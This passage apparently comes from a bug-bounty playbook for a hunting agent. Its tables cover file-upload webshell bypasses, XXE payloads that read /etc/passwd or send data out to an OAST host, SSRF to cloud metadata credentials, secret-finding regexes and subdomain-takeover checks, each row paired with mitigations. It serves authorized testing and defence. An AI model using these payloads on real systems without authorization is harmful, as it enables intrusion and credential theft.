| U4 | Trailing dot/space (Windows) | `shell.php.`, `shell.php `, `shell.php::$DATA`, `shell.asp:.jpg` | Executes as `.php` after Win32 strips the suffix; `::$DATA` writes the base name | `shell.php` executes | Strip trailing dots/spaces; reject `:` in filenames | [MS naming](https://learn.microsoft.com/en-us/windows/win32/fileio/naming-a-file); OWASP CS (ADS `shell.php::$DATA`) |
| U5 | Content-Type swap | multipart part header `Content-Type: image/png` with PHP body; and `text/html` with HTML body | Download response `Content-Type` **follows the declared part type** ⇒ server trusts it | Send the same body twice with different part types; identical response headers ⇒ server decides | Server-side type from decoded bytes (magic), not the part header | RFC 6266 §4.2; OWASP CS "don't trust Content-Type" |
| U6 | Magic-byte polyglot | `GIF89a;<?php echo 7*7;?>` named `x.gif`; then `x.gif.php` | If stored as `.php`: `49` in body. If parsed as image: re-encode strips the PHP | A pure `<?php ...` file with `.php` extension executes — proves the handler, then the polyglot proves the bypass | Decode-and-re-encode images (drops trailing payload); store under generated name | OWASP CS "decode and re-encode" |
| U7 | `.htaccess` / `.user.ini` upload | Upload `.htaccess` with `AddType application/x-httpd-php .lol` then `x.lol`; or `.user.ini` with `auto_prepend_file=x.jpg` | `x.lol` executes; or every `.php` in the dir prepends your file | `x.lol` returns source/404 before the `.htaccess` is uploaded | `AllowOverride None` on upload dirs; block dotfiles; **`.user.ini` is only read by CGI/FastCGI SAPI** | [PHP per-user ini](https://www.php.net/manual/en/configuration.file.per-user.php) (read 2026-11-27): processed *only* by CGI/FastCGI; default name `.user.ini`; `user_ini.cache_ttl` default **300 s** — a `.user.ini` probe has a 5-minute delay before it can fire. **Do not report a negative inside the cache window.** |
| U8 | SVG with script | `<svg xmlns="http://www.w3.org/2000/svg" onload="fetch('//oast/'+document.domain)">` | OAST hit when the SVG is opened as a document | A normal HTML page with the same fetch hits the listener | `Content-Disposition: attachment` + `X-Content-Type-Options: nosniff` on the object response | RFC 6266 §4.2; nosniff alone does **not** stop `image/svg+xml` script execution on top-level navigation — attachment is the load-bearing directive |
| U9 | Filename traversal in multipart | part `filename="../../../../var/www/html/x.php"` | File appears outside the upload dir (read it back at the escaped path) | `filename="x.php"` writes inside the dir — proves the writer honours the name field | `basename()` the client filename before any join | CWE-22 + CWE-434; same containment kill as T1 |
| U10 | Presigned S3 PUT: header not in signed scope | Take the presigned PUT URL and add `Content-Type: text/html` (or `Content-Disposition: inline`) | 200 ⇒ that header was not signed; object then serves as HTML | Presigned URL with `Content-Type` in `X-Amz-SignedHeaders` returns **403 `SignatureDoesNotMatch`** when you change it | Sign `content-type`/`content-disposition` in `X-Amz-SignedHeaders`; mint per-key, short TTL | [S3 presigned upload](https://docs.aws.amazon.com/AmazonS3/latest/userguide/using-presigned-url.html) (read 2026-11-27) |
| U11 | Presigned S3 PUT: key swap | Rewrite the path in the signed URL to `users/victim_102/avatar.png` | 403 `SignatureDoesNotMatch` (key is in the canonical request) — **if it 200s, the key was not bound** | Same URL unmodified PUT 200 and object exists under the intended prefix | Key fixed in the signature; finalize re-reads key/type from storage, not from the request body | S3 presigned doc: same key overwrite semantics ("If an object with the same key already exists... S3 replaces the existing object") |
| U12 | S3 `response-content-type` override on a signed GET | Append `&response-content-type=text/html` (and `&response-content-disposition=inline`) to a presigned GET | If the parameter is not in the signature, the object renders as HTML ⇒ stored XSS on the bucket origin | Request without the override returns the stored type | Include `response-content-type`/`response-content-disposition` in the signed query, or serve via CloudFront with a response-headers policy | [S3 GetObject](https://docs.aws.amazon.com/AmazonS3/latest/API/API_GetObject.html) (read 2026-11-27): `response-content-type` "Sets the `Content-Type` header of the response". Whether an *unsigned* added param is rejected depends on SigV4 canonicalization — **probe per URL, do not assume** |
| U13 | GCS signed URL (`X-Goog-*`) | Same idea with `X-Goog-SignedHeaders=host` only; try adding `response-content-type` | If accepted, object renders as HTML | A URL signed with `content-type` in `X-Goog-SignedHeaders` rejects a type change | Include the header in `X-Goog-SignedHeaders`; put `response-content-disposition` in the signed string | [GCS V4 signing](https://cloud.google.com/storage/docs/access-control/signing-urls-manually) (read 2026-11-27) |
| U14 | Zip-slip via archive upload | zip with member `../../../../tmp/pwn.txt`, then read `/tmp/pwn.txt` through any file read | Marker content readable outside extraction dir | Member `ok.txt` inside the dir is readable — proves extraction ran | Canonicalize each member against destination root; reject absolute/`..`/symlink members | Python `tarfile` `data` filter (default since 3.14) per skill; CWE-22 |
| U15 | Image converter (ImageMagick/GS) | SVG with `<image href="http://oast/x">` or PS with `%pipe%id` | OAST hit, or converter error `attempt to perform an operation not allowed by the security policy` | A plain PNG upload converts fine — proves the converter ran | ImageMagick policy denying `@` indirect reads, `MSL`/`EPHEMERAL`/`URL` coders, and delegates | skill:insecure_file_uploads (ImageMagick policy) |

**Kill row template for U1–U4 (the common case):** mechanism = *server determines content and name*: decode bytes, identify type by magic, write under a server-generated name whose extension comes from the server's own allow-list, upload dir has no interpreter handler. Observation = all probes return 2xx with a stored URL like `/media/8f3c21.jpg` containing no `.php`/`.html` segment; `GET` returns `Content-Type: image/jpeg`, body has no `<?php`, and the same object requested with a `.php` suffix returns 404. Control = the same probes against an extension-regex validator preserve `.php` and the `GET` returns the echo marker.

---

## 4. XXE

### 4.1 Parser defaults in 2025–2026 — the table most writeups get wrong

| Parser | Default behaviour today | Implication for the probe | Source + date |
|---|---|---|---|
| **libxml2 ≥ 2.9.0** | Entity substitution disabled by default; "no need to disable the loading of external entities, unless there is the need to resolve internal entity references with `LIBXML_NOENT`, `LIBXML_DTDVALID`, or `LIBXML_DTDLOAD`" | An XXE needs the app to have *opted in* via `LIBXML_NOENT`/`DTDLOAD` | [PHP: libxml_disable_entity_loader](https://www.php.net/manual/en/function.libxml-disable-entity-loader.php) (read 2026-11-27) |
| **libxml2 ≥ 2.13.0** | New `XML_PARSE_NO_XXE` parser option disables loading of external entities **or DTDs**, "most useful in connection with XML_PARSE_NOENT" | A hardened 2.13+ build can expand internal entities while still refusing external ones — "internal entity expansion works" ≠ "external entities work" | [libxml2 2.13.0 release](https://gitlab.gnome.org/GNOME/libxml2/-/releases/v2.13.0) (2024-06-12); `LIBXML_NO_XXE` exposed in PHP ≥ 8.4 per the PHP manual above |
| **PHP 8** | `libxml_disable_entity_loader()` **deprecated as of 8.0.0**; "relying on this function is highly discouraged" | Finding `libxml_disable_entity_loader(true)` on PHP 8 is reading dead code, not a control. Judge by `LIBXML_NOENT`/`LIBXML_DTDLOAD` flags instead | same PHP page |
| **lxml (Python)** | **Since lxml 5.0**: "lxml no longer expands external entities (XXE) by default... The new default is `resolve_entities='internal'`" | `lxml.etree.parse()` on 5.x does **not** read `file://`; a finding needs `resolve_entities=True` (or lxml 4.x) | [lxml 5.0.0 changelog](https://lxml.de/5.0/changes-5.0.0.html) (2023-12-29); [lxml FAQ](https://lxml.de/FAQ.html) (read 2026-11-27) |
| **Python stdlib (`xml.etree`, `xml.dom`, `xml.sax`)** | Expat "by default... does not access local files or create network connections" | Stdlib parsing is not XXE-prone; billion-laughs/quadratic-blowup still apply (Expat < 2.7.2) | [Python xml security](https://docs.python.org/3/library/xml.html) (read 2026-11-27) |
| **Java JAXP (`DocumentBuilderFactory`)** | **FSP is on by default, but "the default configuration does not restrict external entity resolution"** — JDK "does not restrict external connections by default, so explicit configuration is necessary" | A plain `DocumentBuilderFactory.newInstance().newDocumentBuilder().parse(untrusted)` **is still XXE-vulnerable in 2026** unless the app set `ACCESS_EXTERNAL_DTD`/`disallow-doctype-decl` | [JAXP Security Guide (JDK 17)](https://docs.oracle.com/en/java/javase/17/security/java-api-xml-processing-jaxp-security-guide.html) (read 2026-11-27) |
| **Java StAX (`XMLInputFactory`)** | DTD processing defaults **enabled**; external-entity default **unspecified** | Must set `SUPPORT_DTD=false` **and** `IS_SUPPORTING_EXTERNAL_ENTITIES=false`; FSP unsupported for StAX | [OWASP XXE CS](https://cheatsheetseries.owasp.org/cheatsheets/XML_External_Entity_Prevention_Cheat_Sheet.html) (read 2026-11-27) |
| **.NET `XmlReader` / `XmlReaderSettings`** | `DtdProcessing` default is **`Prohibit`** | A modern `XmlReader.Create(stream)` with default settings is safe; unsafe requires `DtdProcessing.Parse` **and** a non-null `XmlResolver` | [MS Learn XmlReaderSettings.DtdProcessing](https://learn.microsoft.com/en-us/dotnet/api/system.xml.xmlreadersettings.dtdprocessing) (read 2026-11-27) |
| **.NET `XmlDocument` / `XmlTextReader`** | `XmlDocument` safe from 4.5.2 (resolver null by default); **`XmlTextReader` unsafe by default below 4.5.2**, and in 4.0–4.5.2 the default is still `Parse` | `XmlTextReader` is the finding; `XmlDocument` on old framework is the finding | OWASP XXE CS .NET section, quoting Dean Fleming's test matrix (read 2026-11-27) |
| **ASP.NET `Web.config`** | Effective framework version = `httpRuntime targetFramework`, **not** the assemblies' — omitting it keeps unsafe-by-default behaviour | Check `Web.config` for `<httpRuntime targetFramework="4.5.2+" />` | OWASP XXE CS .NET/ASP.NET section |

### 4.2 XXE technique rows

| # | Technique | Exact probe | Oracle | Positive control | Kill | Source |
|---|---|---|---|---|---|---|
| X1 | In-band general entity | `<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/passwd">]><r>&x;</r>` POSTed as `Content-Type: application/xml` | Response (or its transformed output) contains `root:x:0:0:` | Benign doc with same root element, no DTD, returns 200 parsed | `disallow-doctype-decl=true` (or `DtdProcessing.Prohibit`); empty `ACCESS_EXTERNAL_DTD` | OWASP XXE CS; JAXP guide |
| X2 | PHP filter wrapper in entity | `<!ENTITY x SYSTEM "php://filter/convert.base64-encode/resource=/etc/passwd">` | Base64 blob in response decoding to `root:x` | `resource=/etc/hostname` returns base64 of the hostname | Same as X1 — refuses the DTD before the wrapper is resolved | PHP wrappers + OWASP CS |
| X3 | Error-based (no output) | `<!ENTITY % p SYSTEM "file:///nonexistent">%p;` → parser error text | 500 body contains the resolved path or `failed to load external entity` | A *valid* DTD URL returns 200 — proves external DTD loading is on | DTD loading off; error handler returns generic 500 | skill:xxe; lxml FAQ |
| X4 | OOB via parameter entity + external DTD | `<!DOCTYPE r [<!ENTITY % p SYSTEM "http://oast/PE-<token>.dtd">%p;]>` where the DTD holds `<!ENTITY % f SYSTEM "file:///etc/passwd"><!ENTITY % e "<!ENTITY &#x25; send SYSTEM 'http://oast/?%f;'>">%e;%send;` | `check_callback_hits(token)` shows HTTP fetch of `PE-<token>.dtd` | A direct external entity to the same OAST host produces a hit — proves egress + listener | Reject DOCTYPE; empty resolver; egress deny | XML 1.0 §4.2.2/§4.4.3 (a non-validating processor *may* skip external entities — absence of a hit does not prove safety), OWASP CS |
| X5 | XInclude (works when DTD is blocked) | `<r xmlns:xi="http://www.w3.org/2001/XInclude"><xi:include href="file:///etc/passwd" parse="text"/></r>` | Response body contains `root:x` | `href="file:///etc/hostname"` returns the hostname | XInclude off on the parser (`setXIncludeAware(false)`), independently of entities | JAXP guide lists XInclude as a separate construct; OWASP CS "Keep XInclude disabled unless explicitly required" |
| X6 | XSLT `document()` | Upload an XSLT with `<xsl:copy-of select="document('file:///etc/passwd')"/>` and reference it | Transformed output contains `root:x` | `document('file:///etc/hostname')` returns hostname | `ACCESS_EXTERNAL_DTD=""` **and** `ACCESS_EXTERNAL_STYLESHEET=""` on the TransformerFactory | JAXP guide; OWASP CS TransformerFactory snippet |
| X7 | SVG upload | `<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink"><text xlink:href="&ex;">` with `<!DOCTYPE svg [<!ENTITY ex SYSTEM "file:///etc/passwd">]>` | Rendered SVG text contains file bytes; or OAST hit | Benign SVG renders text | Same parser hardening on the SVG rasterizer/preview path | OWASP CS; skill:xxe Office/SVG section |
| X8 | DOCX/XLSX/ODT repackage | Unzip, edit `word/document.xml` (or `xl/workbook.xml`, `content.xml`) to add DOCTYPE+entity, rezip, upload | Preview/extracted text contains `root:x`, or OAST | Repackage with a benign edit only — must still upload 200 (proves the rejection is the DTD) | Parse embedded XML with same hardened config; reject parts carrying a DTD | OWASP CS; skill:xxe |
| X9 | SSRF through XXE | `<!ENTITY x SYSTEM "http://169.254.169.254/latest/meta-data/iam/security-credentials/">` | Entity value is the role name / metadata body | Entity pointing at your OAST host produces a hit — proves entity dereference | DOCTYPE reject; plus egress deny (defence in depth) | XML 1.0 §4.2.2; AWS IMDS doc |
| X10 | UTF-16 charset transmutation past a UTF-8 WAF | Same body re-encoded UTF-16 with `Content-Type: application/xml; charset=utf-16` + BOM | Parser resolves the entity (200 with `root:x`) while the edge logged no rule id | UTF-8 baseline gets a WAF block with a rule id — the pair proves the encoding skipped inspection | Edge decodes per declared charset, or rejects non-UTF-8 XML | XML 1.0 Appendix F (encoding autodetection); skill:xxe |

---

## 5. Information disclosure

### 5.1 Channel table

| # | Channel | Exact probe | Oracle | Positive control | Kill | Source |
|---|---|---|---|---|---|---|
| D1 | `.git` directory | `GET /.git/HEAD` → `ref: refs/heads/main` as `text/plain`; then `/.git/config`, `/.git/logs/HEAD`; rebuild with `git-dumper` | Real ref string + `[core] repositoryformatversion` in config | `/robots.txt` on same host returns 200 — proves static serving works | Static handler with no dotfile mapping; document root excludes `.git` | [gitrepository-layout](https://git-scm.com/docs/gitrepository-layout) (read 2026-11-27): `HEAD` is a symref to `refs/heads/`; `config` holds `core.repositoryformatversion` |
| D2 | `.git` when `/.git/` is 403 | `/.git/config`, `/.git/logs/HEAD`, `/.git/index`, `/.git/objects/info/packs` directly | 200 with git content despite directory 403 | Directory listing 403 but `/index.html` 200 — proves only listing is blocked | Deny the whole dot-directory, not just the listing | same; skill:information_disclosure |
| D3 | `.svn` / `.hg` | `/.svn/entries`, `/.svn/wc.db`, `/.hg/requires`, `/.hg/store/00changelog.i` | `wc.db` is SQLite (`SQLite format 3`); `.hg/requires` lists `dotencode`, `fncache`, `revlogv1` | `/.hg/requires` returns those lines — proves an hg repo | Deny dot-directories | ⚠️ **UNVERIFIED** for `.hg/requires` content specifics — no Mercurial doc read this run |
| D4 | `.env` variants | `/.env`, `/.env.local`, `/.env.production`, `/.env.dev`, `/.env.bak`, `/.env.example`, `/config/.env`, `/.env.save` | `APP_KEY=base64:…`, `DB_PASSWORD=…`, `AWS_ACCESS_KEY_ID=AKIA…` | `.env.example` often exists legitimately and returns 200 with placeholder values — treat *that* as the control, not the finding | Dotfile deny; build-time injection instead of shipped files | skill:information_disclosure; CWE-538 |
| D5 | Source maps | Read the `//# sourceMappingURL=` comment from each bundle, then `GET` the `.map` | 200 JSON with `sources` + `sourcesContent` containing original `.ts`/unlinked routes | A sibling bundle *with* a known map returns 200 and yields sources — proves the harvester works | Do not emit maps to prod, or serve them only to authenticated internal users | Source Map Revision 3 (`sources`, `sourcesContent`) |
| D6 | Spring Actuator | `/actuator`, then `/actuator/env`, `/actuator/heapdump`, `/actuator/threaddump`, `/actuator/configprops`, `/actuator/mappings` | `/actuator` `_links` listing; `env` plaintext `spring.datasource.password`; `heapdump` multi-MB `application/octet-stream` starting `JAVA PROFILE` | `/actuator/health` 200 alone proves the app exposes actuator; a 404 on `env` then shows exposure is `health`-only | `management.endpoints.web.exposure.include=health`; `heapdump` access not unrestricted | [Spring Boot endpoints](https://docs.spring.io/spring-boot/reference/actuator/endpoints.html) (read 2026-11-27): "By default, only the health endpoint is exposed over HTTP and JMX"; "By default, access to all endpoints except for `shutdown` and `heapdump` is unrestricted" — **note the second default: if `include=*` is set, `env`/`configprops` are reachable and only sanitization stands between you and the password** |
| D7 | Django DEBUG traceback | Trigger a 500 (`?id=abc` on an int route) | Yellow technical 500 page with `SECRET_KEY`, settings module, SQL | A handled 400 returns a normal error page — proves the 500 path is reachable | `DEBUG=False` in prod | skill:information_disclosure |
| D8 | Go pprof | `/debug/pprof/`, `/debug/pprof/heap?debug=1`, `/debug/pprof/goroutine?debug=1` | Index page listing `allocs`, `block`, `goroutine`; heap dump text with function names | `/debug/pprof/cmdline` returns the argv string — small, unambiguous | pprof not registered on the public mux | ⚠️ **UNVERIFIED** against Go docs this run; paths are the standard `net/http/pprof` handlers |
| D9 | Swagger / OpenAPI | `/swagger-ui.html`, `/swagger-ui/`, `/v3/api-docs`, `/openapi.json`, `/api-docs`, `/swagger.json` | JSON with `"openapi": "3.x"` and `paths` including internal/admin routes | A known-good app route appears in `paths` — proves the doc is this app's | Docs disabled in prod, or auth-gated | skill:information_disclosure |
| D10 | GraphQL introspection | `POST /graphql {"query":"{__schema{types{name fields{name}}}}"}` | `data.__schema.types` with names; look for `admin*`, `internal*`, mutations not in the UI | A bogus field returns `errors` with `Cannot query field` — proves the endpoint is GraphQL before blaming introspection-off | Introspection disabled in prod; persisted queries only | GraphQL spec §4 (introspection) |
| D11 | Cloud storage buckets | `GET https://<bucket>.s3.amazonaws.com/?list-type=2`, `https://storage.googleapis.com/<bucket>`, `https://<account>.blob.core.windows.net/<container>?restype=container&comp=list` | XML `ListBucketResult` with `<Key>` entries; GCS JSON `items[]`; Azure `EnumerationResults` | A bucket you own returns the same XML shape — calibrates the parser | Block Public Access; bucket policy denying `s3:ListBucket` to `*` | ⚠️ **UNVERIFIED** response-shape details beyond S3's `ListBucketResult` |
| D12 | CI logs | Search build logs for `AWS_SECRET_ACCESS_KEY`, `CI_JOB_TOKEN`, `GITHUB_TOKEN`, `docker login -p`, `npm_…` | A token that then **works** (D13) | A redacted log shows `***` — proves redaction is on, so an unredacted hit is meaningful | Secret masking in CI; short-lived OIDC tokens instead of static keys | skill:information_disclosure; CWE-532 |
| D13 | JS bundle secrets | Regex bundles for `AKIA[0-9A-Z]{16}`, `sk_live_[0-9a-zA-Z]{24,}`, `AIza[0-9A-Za-z_-]{35}`, `hooks.slack.com/services/…`, `postgres://[^:]+:[^@]+@` | Key appears **and** a read-only call succeeds | Same regex against a bundle containing a known-dead test key yields a match the validator rejects — calibrates the validator | Publishable keys only client-side; secret-class keys server-side | skill:information_disclosure §3.1 |

### 5.2 The oracle discipline: live secret vs key-shaped string

| Class | Shape | Read-only validation (non-destructive) | Live | Dead |
|---|---|---|---|---|
| AWS access key | `AKIA…` + secret | `aws sts get-caller-identity` | 200 with `Account`/`Arn` | `InvalidClientTokenId` |
| Stripe secret | `sk_live_…` | `GET https://api.stripe.com/v1/balance` | 200 with `available` | 401 `invalid_api_key` |
| Slack webhook | `hooks.slack.com/services/T…/B…/…` | **Do not POST.** A `POST` is still a message — suppress it | ⚠️ **UNVERIFIED** — no Slack doc read; treat any POST as an outbound side effect needing permission |
| Google API key | `AIza…` | `GET https://maps.googleapis.com/maps/api/geocode/json?address=x&key=…` | 200 `OK` | `REQUEST_DENIED` |
| Publishable (not a finding) | `pk_live_…`, Firebase client `AIza…`, browser Maps key | — | — | by design public; report only if *unrestricted* |

Rule: a regex hit is a **lead**. The finding is "the string authenticated a read-only call and returned data". Never file on shape alone, and never validate by writing.

---

## 6. Subdomain takeover

### 6.1 Provider fingerprint table (2026 state)

Status reflects [can-i-take-over-xyz](https://github.com/EdOverflow/can-i-take-over-xyz) HEAD read this run (2026-11-27), plus vendor docs where noted. "Not vulnerable" means the provider now requires proof of domain control — treat the fingerprint as a *lead*, not a finding.

| Provider | DNS shape | Fingerprint in body / behaviour | 2026 status | Proving claimability without claiming | Source |
|---|---|---|---|---|---|
| **AWS S3** | `CNAME → <bucket>.s3.amazonaws.com` or `s3-website-<region>.amazonaws.com` | **404** + XML `<Code>NoSuchBucket</Code><Message>The specified bucket does not exist</Message>` + the requested `<BucketName>` echoed (measured, E3) | Vulnerable | `GET http://<bucket>.s3.amazonaws.com/` returns that XML **and** an authenticated `HeadBucket` on the name from your own account returns 404 — proves the namespace is free without creating it | can-i-take-over-xyz row AWS/S3; E3 measurement 2026-11-27 |
| **AWS CloudFront** | `CNAME → dxxxx.cloudfront.net` | `ViewerCertificateException` / certificate mismatch | **Not vulnerable** | Adding an alternate domain returns `CNAMEAlreadyExists` while the victim's distribution exists; after deletion, binding requires a cert covering the name | can-i-take-over-xyz row Cloudfront; skill:subdomain_takeover CDN row |
| **AWS Elastic Beanstalk** | `CNAME → *.elasticbeanstalk.com` | `NXDOMAIN` | Vulnerable | `dig` returns NXDOMAIN while the CNAME still points at it | can-i-take-over-xyz (Vulnerable, CI-verified) |
| **GitHub Pages** | `CNAME → <user>.github.io` | **404** + `<strong>There isn't a GitHub Pages site here.</strong>` + `<title>Site not found &middot; GitHub Pages</title>` (measured, E3) | Vulnerable (but the custom domain must be *unverified*) | Check for a `_github-pages-challenge-<owner>` TXT record; if absent and the repo/site is gone, the name is claimable. **Do not create the repo to prove it.** | [GitHub Pages troubleshooting](https://docs.github.com/en/pages/configuring-a-custom-domain-for-your-github-pages-site/troubleshooting-custom-domains-and-github-pages): "The domain name must be unique across all GitHub Pages sites"; "Domain name taken... make the domain available for your own use by verifying it first"; wildcard DNS warning. (read 2026-11-27) |
| **Heroku** | `CNAME → <app>.herokudns.com` / `herokuapp.com` | `No such app` | **Edge case** | `GET https://<app>.herokuapp.com/` → `No such app`; claim requires a Heroku app with that exact name — check name availability via the API, not by creating | can-i-take-over-xyz (Edge case) |
| **Azure App Service** | `CNAME → <app>.azurewebsites.net`; `A →` app IP | `NXDOMAIN` for the `*.azurewebsites.net` name | Vulnerable | Azure requires a `_asuid.<subdomain>` TXT equal to the app's **Custom Domain Verification ID** before binding; if the TXT is absent the name is claimable, and the check is `dig TXT _asuid.<sub>` | [Azure: map/migrate custom DNS](https://learn.microsoft.com/en-us/azure/app-service/manage-custom-dns-migrate-domain): TXT host `_asuid`/`_asuid.www`, value = "Domain verification ID" (read 2026-11-27) |
| **Azure (broad)** | `cloudapp.net`, `cloudapp.azure.com`, `blob.core.windows.net`, `azure-api.net`, `azureedge.net`, `azurecontainer.io`, `database.windows.net`, `search.windows.net`, `azurecr.io`, `redis.cache.windows.net`, `servicebus.windows.net`, `visualstudio.com` | `NXDOMAIN` | Vulnerable (per repo) | `dig` NXDOMAIN on the service hostname while the CNAME persists | can-i-take-over-xyz row Microsoft Azure (Vulnerable; long domain list) |
| **Netlify** | `CNAME → <site>.netlify.app` | `Not Found - Request ID:` | **Edge case** | Netlify requires domain ownership (TXT `_netlify`); a 404 alone is not claimable | can-i-take-over-xyz (Edge case) |
| **Vercel** | `CNAME → cname.vercel-dns.com` | `DEPLOYMENT_NOT_FOUND` | **Edge case** | Requires TXT `_vercel` verification before the domain binds | can-i-take-over-xyz (Edge case) |
| **Shopify** | `CNAME → shops.myshopify.com` | `Sorry, this shop is currently unavailable` | **Edge case** | Requires the store handle to be re-created; Shopify validates domain ownership | can-i-take-over-xyz (Edge case) |
| **Fastly** | `CNAME → <service>.fastly.net` / `global.ssl.fastly.net` | `Fastly error: unknown domain` | **Not vulnerable** | Binding requires the customer to add the domain in their service; an unknown-domain error alone does not grant control | can-i-take-over-xyz (Not vulnerable) |
| **Tumblr** | `CNAME → domains.tumblr.com` | `Whatever you were looking for doesn't live here` | **Edge case** | Blog name re-registration is rate-limited/first-come; do not claim | can-i-take-over-xyz (Edge case) |
| **Bitbucket** | `CNAME → <user>.bitbucket.io` | `Repository not found` | Vulnerable | A new repo can claim the `<user>.bitbucket.io` name; verify the name is free via the API | can-i-take-over-xyz (Vulnerable, CI-verified) |
| **Cargo Collective** | `CNAME → <site>.cargocollective.com` | `404 Not Found` | Vulnerable | Site name re-registration | can-i-take-over-xyz (Vulnerable) |
| **Surge.sh** | `CNAME → na-west1.surge.sh` | `project not found` | Vulnerable | `surge` CLI can claim a project name | can-i-take-over-xyz (Vulnerable, CI-verified) |
| **Pantheon** | `CNAME → *.pantheonsite.io` | `404 error unknown site!` | Vulnerable | Site name re-registration | can-i-take-over-xyz (Vulnerable) |
| **Unbounce / Zendesk / Fly.io** | — | `The requested URL was not found`, `Help Center Closed`, `404 Not Found` | **Not vulnerable** | These providers now enforce ownership; the fingerprint is a dead lead | can-i-take-over-xyz (Not vulnerable) |

**Note on GitHub Pages measured today (E3):** `GET https://<random>.github.io/` returns **404** with an ~9 KB HTML body whose `<p><strong>There isn't a GitHub Pages site here.</strong></p>` is the marker, plus `<title>Site not found &middot; GitHub Pages</title>` and `<h1>404</h1>`. So the marker **is** a reliable oracle for "no site at this `<user>.github.io` name". It proves the *namespace slot* is empty — it does **not** prove your victim's custom domain can bind, because GitHub binds custom domains by CNAME-file claim **and** refuses a name already verified by another account ("The domain name must be unique across all GitHub Pages sites"). Use the marker for the dangling-CNAME lead, then the `_github-pages-challenge-<owner>` TXT check for claimability.

> Method note: a first attempt via PowerShell `Invoke-WebRequest` on a 404 threw and I read an empty stream, briefly suggesting "no marker". Re-reading the body from the exception's response stream showed the marker. **Lesson for the hunting agent: a 404 body is only readable if you drain the error response — most clients discard it, and that alone manufactures false negatives on every fingerprint-based check in this section.**

### 6.2 DNS record types and what each proves

| Record | Probe | What a positive proves | Kill / caveat | Source |
|---|---|---|---|---|
| **CNAME** | `dig +short CNAME sub.example.com`, then `dig +short A <target>` | Target is a third-party endpoint; if NXDOMAIN at target, the binding is dangling | Provider now requires TXT/`asuid` proof of control (Azure, Vercel, Netlify) | RFC 1034 §3.6.2 |
| **A / AAAA** | `dig +short A sub.example.com` | IP belongs to a provider whose pool recycles (legacy Azure, Heroku) | Finding requires the provider to bind by name, not by IP — most no longer do | can-i-take-over-xyz rows |
| **NS delegation** | `dig NS sub.example.com`; then `dig @<ns> sub.example.com SOA` | Child zone delegated to nameservers in a domain that lapsed ⇒ register the NS domain and serve the child | Kill: authoritative `aa` flag + current SOA serial from those servers, and RDAP shows an active registration for the NS domain | RFC 1034 §4.2.1/§4.3.2; RFC 1035 §4.1.1 (`AA`), §3.3.13 (SOA) |
| **MX** | `dig +short MX sub.example.com`; then SMTP `EHLO`, `MAIL FROM`, `RCPT TO:<x@sub>` | Mail provider still accepts the domain without verification ⇒ mail interception | Kill: RCPT returns 550/551/553, or the provider's admin API demands a TXT token | RFC 5321 RCPT reply codes |
| **SOA** | `dig SOA example.com` | Serial/mname identifies the DNS operator; a stale serial suggests an abandoned zone | Not itself a takeover vector | RFC 1035 §3.3.13 |
| **TXT artifacts** | `dig TXT _github-pages-challenge-<owner>.sub`, `_dnsauth.sub`, `_asuid.sub`, `_vercel.sub`, `_netlify.sub` | Present ⇒ provider has an ownership proof on file ⇒ **not** claimable by you | Cheapest *negative* oracle in the class: one `dig` closes the lead | GitHub docs (challenge TXT); Azure docs (`_asuid`) |

### 6.3 The claim gate (why "claimable" is not "claimed")

Never create the resource to prove it. The defensible position is:

1. DNS still points at the provider (CNAME/A present, target NXDOMAIN or provider's unclaimed marker).
2. No ownership TXT (`_github-pages-challenge-*`, `_asuid*`, `_dnsauth*`, `_vercel`, `_netlify`) exists in the zone.
3. The provider's *public* documentation says binding requires that TXT ⇒ the name is unclaimed **and** you have not touched it.
4. Report steps 1–3 plus the provider doc URL. If the program requires proof of control, claim only with written authorization, serve a harmless file at a random path (never the index), and remove it after.

Kill row (the common case): mechanism = provider requires proof of name control (verified custom-domain TXT, or a TLS cert covering the name) before binding, and the backing resource still exists. Observation = CNAME target returns 200 with real content and a cert whose SAN is the customer name; the unclaimed marker is absent; a claim attempt returns `CNAMEAlreadyExists`/`BucketAlreadyExists`/"domain already taken"; `dig TXT _asuid.sub` returns the customer's verification ID. Control = a genuinely dangling record returns the unclaimed marker with 404 and has **no** `_asuid`/`_dnsauth`/`_github-pages-challenge` TXT, and the claim flow reaches its create step.

---

## 7. Dead techniques — do not spend the budget

Each entry: what it was, why it is dead, and the cheapest way to confirm the target is *not* an exception.

| Technique | Why dead (evidence) | One-probe recheck |
|---|---|---|
| `libxml_disable_entity_loader(true)` as the control to look for | Deprecated in PHP 8.0.0; libxml ≥ 2.9.0 disables entity substitution by default. Presence in code proves nothing either way | Look for `LIBXML_NOENT`/`LIBXML_DTDLOAD` flags in the same call |
| "PHP 8 is safe from XXE" | Only true if the app doesn't pass `LIBXML_NOENT`; the function's removal does not harden `DOMDocument::loadXML($x, LIBXML_NOENT)` | Send X1 and X2 |
| `lxml` default XXE | Since **lxml 5.0** default is `resolve_entities='internal'` — external entities not expanded | `pip show lxml`; if ≥ 5.0 look for explicit `resolve_entities=True` |
| `.NET XmlReader` XXE by default | `DtdProcessing` defaults to `Prohibit` | Only worth probing if code sets `DtdProcessing.Parse` |
| Java "FSP on by default ⇒ safe" | JAXP guide: FSP on, but "the default configuration does not restrict external entity resolution" | Send X1 — this one is **still live** in 2026 |
| Null-byte truncation (`%00.png`) | PHP ≥ 5.3.4 rejects NUL in paths; modern runtimes throw | Send T9 once; a `ValueError` is the kill |
| Overlong UTF-8 (`%c0%af`) | Modern strict decoders reject overlong sequences | Send T4 once |
| `192.0.0.192` as *the* Oracle metadata IP | Modern OCI documents `169.254.169.254/opc/v2/` + `Authorization: Bearer Oracle`; `192.0.0.192` is the legacy path, and a disabled legacy endpoint answers **404**, which is indistinguishable from "not OCI" unless you also probe v2 | Probe v2 first (`/opc/v2/instance/` with the Bearer header); a 404 on `/opc/v1/` with a 200 on v2 is a *hardened OCI* instance, not a miss |
| `169.254.169.254` bare GET as the AWS proof | IMDSv2 default ⇒ 401. A 401 is a *method-control* finding, not a negative | Add the `PUT /latest/api/token` flow |
| `gopher://` assumed available in Java/OkHttp sinks | Modern clients restrict schemes; support is per-client | Send S9; a scheme error is the kill |
| `.user.ini` judged inside 5 minutes | `user_ini.cache_ttl` default **300 s** | Wait ≥ 300 s or force a PHP-FPM reload before declaring negative |
| Source-map finding from `sourceMappingURL` alone | The comment can exist while the `.map` 404s | `GET` the map; require `sourcesContent` |
